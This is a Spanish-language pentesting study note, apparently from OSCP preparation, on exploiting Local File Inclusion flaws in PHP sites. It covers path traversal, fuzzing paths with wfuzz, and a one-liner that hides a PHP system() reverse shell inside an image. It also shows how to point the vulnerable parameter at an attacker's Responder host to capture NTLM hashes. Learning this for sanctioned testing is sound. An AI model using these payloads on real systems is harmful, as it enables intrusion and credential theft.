Cuando tenemos una Url del siguiente tipo:

`https://example-site.com/?module=contact.php`

Puede ser interesante comprobar si existe la posibilidad de dar un valor detras del signo "=".

Probaremos intentanto ir a la raiz ../../../../ y poniendo nuestra ruta, podemos poner tantos  ../ como queramos, una vez en la raiz no puede retroceder más.

_[WordLisrt LFI](https://github.com/rdebikkhu/OSCP/wiki/WordList-LFI) de rutas a archivo interesantes para comprobar._

![ejemplo de error que indica que puede ser vulnerable](https://websistent.com/wp-content/uploads/2010/10/error_in_require_function.png)

Código vulnerable:

`include $_GET[‘pagina’];`


Codigo NO vulnerable:


`include(‘pagina.php’);`

Cuando queremos introducir un archivo, es interesante saber la estructura de la maquina por dentro, podemos fuzzear un poco con la listas de seclists en busqueda de algún directorio donde ya sea a través de crear logs como peticiones con codigo incrustado para luego leerlos, o si la pagina web nos da la oportunidad de subir algún archivo, saber donde se guarda ese archivo.

primero creamos un archivo con una url valida y otra no valida, la diferencia puede ser el leght o el codigo de respuesta. del wfuzz:

wfuzz -c -z file,prueba.txt http://IP/ejemplo/ejemplo.php?file=../../../../..FUZZ 

![image](https://github.com/rdebikkhu/OSCP/assets/120308684/1f0243c8-2b18-478a-a161-39e35c0d8c7c)

con esto creamos el siguiente comando: 
wfuzz --hw 108 -c -z file,prueba.txt http://IP/ejemplo/ejemplo.php?file=../../../../..FUZZ 

para evitar los invalidos

 para crear un archivo envenenado oculto en una imagen podemos hacer lo siguiente:

echo'<?php system(reverse shell) ?>' | cat imagenbuena > imagenmala.jpg

como por ejemplo esta reverse shell de nc con un payload de https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Bind%20Shell%20Cheatsheet.md

![image](https://github.com/rdebikkhu/OSCP/assets/120308684/365e300f-e065-4637-baf5-d2c9bd766cb0)










Una vez detectada, podemos usar "Responder" para capturar el hash ntlm.
Para esto tenemos que poner responder a la escucha, y en vistar la web para que se comunique con nuestro responder a la escucha.

`https://example-site.com/?module=[IP responder]\loquesea`

En ese momento puede capturar el hash para intentar ser desencriptado.